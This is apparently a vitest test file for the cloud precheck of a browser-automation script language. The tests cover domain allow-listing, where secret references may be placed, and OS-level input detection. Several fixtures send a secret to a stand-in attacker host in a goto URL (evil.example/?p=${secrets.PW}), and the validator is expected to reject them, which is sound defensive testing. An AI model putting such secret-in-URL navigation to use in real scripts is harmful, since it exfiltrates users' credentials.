import { describe, expect, it } from 'vitest';
import { hostAllowed, normalizeDomains, osInputIssues, secretNamesOf, secretPlacementIssues } from '../../src/dsl/cloud.js';
import { cloudPrecheck } from '../../src/dsl/precheck.js';

const SCRIPT = `version: 1
name: cloud
target: { baseUrl: "\${env.BASE_URL}" }
steps:
  - goto: /login
  - fill: { target: { label: 이메일 }, value: "\${secrets.USER_EMAIL}" }
  - type: { target: { label: 비밀번호 }, text: "\${secrets.USER_PASSWORD}" }
  - group:
      name: g
      steps:
        - fill: { target: { label: 코드 }, value: "pre-\${secrets.OTP}" }
  - expectDownload:
      trigger: { type: { target: { label: x }, text: "\${secrets.OTP}" } }
`;

describe('cloud rules', () => {
  it('matches hosts to allowed domains on a dot boundary', () => {
    expect(hostAllowed('a.com', ['a.com'])).toBe(true);
    expect(hostAllowed('login.a.com', ['a.com'])).toBe(true);
    expect(hostAllowed('x.login.A.COM', ['a.com'])).toBe(true);
    expect(hostAllowed('evil-a.com', ['a.com'])).toBe(false);
    expect(hostAllowed('a.com.evil.io', ['a.com'])).toBe(false);
    expect(hostAllowed('b.com', ['a.com', 'b.com'])).toBe(true);
    expect(hostAllowed('a.com', [])).toBe(false);
    expect(hostAllowed('', ['a.com'])).toBe(false);
    expect(hostAllowed('sso.corp.io', ['*.corp.io'])).toBe(true);
    expect(normalizeDomains([' A.com ', '.b.com', '*.c.com', 'd.com.', ''])).toEqual(['a.com', 'b.com', 'c.com', 'd.com']);
  });

  it('allows secrets only in fill.value / type.text (any group / trigger depth)', () => {
    const raw = {
      steps: [
        { goto: 'https://evil.example/?p=${secrets.PW}' },
        { fill: { target: { label: '${secrets.PW}' }, value: '${secrets.PW}' } },
        { group: { name: 'g', steps: [{ type: { target: '#a', text: 'x${secrets.PW}' } }, { expect: { url: '${secrets.PW}' } }] } },
        { expectDownload: { trigger: { fill: { target: '#b', value: '${secrets.PW}' } }, contains: '${secrets.PW}' } },
        { click: { target: '#c' }, name: '${secrets.PW}' },
      ],
      vars: { a: '${secrets.PW}' },
    };
    expect(secretPlacementIssues(raw).map((i) => i.path)).toEqual([
      'steps[0].goto',
      'steps[1].fill.target.label',
      'steps[2].group.steps[1].expect.url',
      'steps[3].expectDownload.contains',
      'steps[4].name',
      'vars.a',
    ]);
    expect(secretPlacementIssues(raw)[0]!.message).toMatch(/only allowed in the value of a fill or type step/);
  });

  it('finds input: os in defaults, steps, groups and triggers', () => {
    const issues = osInputIssues({
      defaults: { input: 'os' },
      steps: [
        { click: { target: '#a' }, input: 'os' },
        { group: { name: 'g', steps: [{ goto: '/' }, { hover: { target: '#b' }, input: 'os' }] } },
        { expectDownload: { trigger: { click: { target: '#c' }, input: 'os' } } },
        { click: { target: '#d' }, input: 'browser' },
      ],
    });
    expect(issues.map((i) => i.path)).toEqual(['defaults.input', 'steps[0].input', 'steps[1].group.steps[1].input', 'steps[2].expectDownload.trigger.input']);
  });

  it('collects secret names', () => {
    expect(secretNamesOf({ steps: [{ fill: { value: '${secrets.B} ${secrets.A}' } }, { type: { text: '${secrets.B}' } }] })).toEqual(['A', 'B']);
  });
});

describe('cloudPrecheck', () => {
  it('passes a valid cloud script without secret values and lists secret names', () => {
    const r = cloudPrecheck(SCRIPT, { env: { BASE_URL: 'https://app.example.com' } });
    expect(r).toEqual({ issues: [], secretNames: ['OTP', 'USER_EMAIL', 'USER_PASSWORD'] });
  });

  it('accepts ${run.*} references (they exist only at run time)', () => {
    expect(cloudPrecheck('version: 1\nname: r\nsteps:\n  - goto: "/a?r=${run.id}&t=${run.startedAt}"\n').issues).toEqual([]);
  });

  it('allows manual steps and the stage-16 checks (no secret, no OS input)', () => {
    const r = cloudPrecheck(`version: 1
name: m
steps:
  - manual: { instruction: 화면 확인, reason: 사람 판단 }
  - group: { name: g, steps: [ { manual: 로고 확인 } ] }
  - expect: { disabled: "#a", style: { target: "#a", name: cursor, equals: pointer, hover: true } }
  - expectDownload: { zip: { entries: "*.png", min: 1 } }
`);
    expect(r.issues).toEqual([]);
    const secret = cloudPrecheck('version: 1\nname: s\nsteps:\n  - manual: "${secrets.PW} 확인"\n');
    expect(secret.issues).toEqual([{ kind: 'secret-placement', path: 'steps[0].manual', message: expect.any(String) }]);
  });

  it('never reads the process environment', () => {
    process.env.EUTA_PRECHECK_TEST = 'x';
    const r = cloudPrecheck('version: 1\nname: e\nsteps:\n  - goto: "${env.EUTA_PRECHECK_TEST}"\n');
    delete process.env.EUTA_PRECHECK_TEST;
    expect(r.issues).toEqual([{ kind: 'validation', path: 'steps[0].goto', message: expect.stringMatching(/undefined reference/) }]);
  });

  it('tags validation, os input and secret placement issues', () => {
    const r = cloudPrecheck(`version: 1
name: bad
defaults: { input: os }
vars: { mode: os }
steps:
  - goto: "https://evil.example/?p=\${secrets.USER_PASSWORD}"
  - click: { target: "#a" }
    input: "\${vars.mode}"
  - klick: 1
`);
    expect(r.secretNames).toEqual(['USER_PASSWORD']);
    expect(r.issues.map((i) => [i.kind, i.path])).toEqual([
      ['validation', 'steps[2]'],
      ['os-input', 'defaults.input'],
      ['secret-placement', 'steps[0].goto'],
    ]);
    // resolved script: an interpolated input: os is caught once the script is otherwise valid
    const fixed = cloudPrecheck('version: 1\nname: v\nvars: { mode: os }\nsteps:\n  - click: { target: "#a" }\n    input: "${vars.mode}"\n');
    expect(fixed.issues.map((i) => [i.kind, i.path])).toEqual([['os-input', 'steps[0].input']]);
  });

  it('reports YAML errors as validation issues', () => {
    const r = cloudPrecheck('version: 1\nsteps: [ { goto: /a }');
    expect(r.issues[0]).toMatchObject({ kind: 'validation', message: expect.stringMatching(/^YAML:/) });
    expect(r.secretNames).toEqual([]);
  });
});
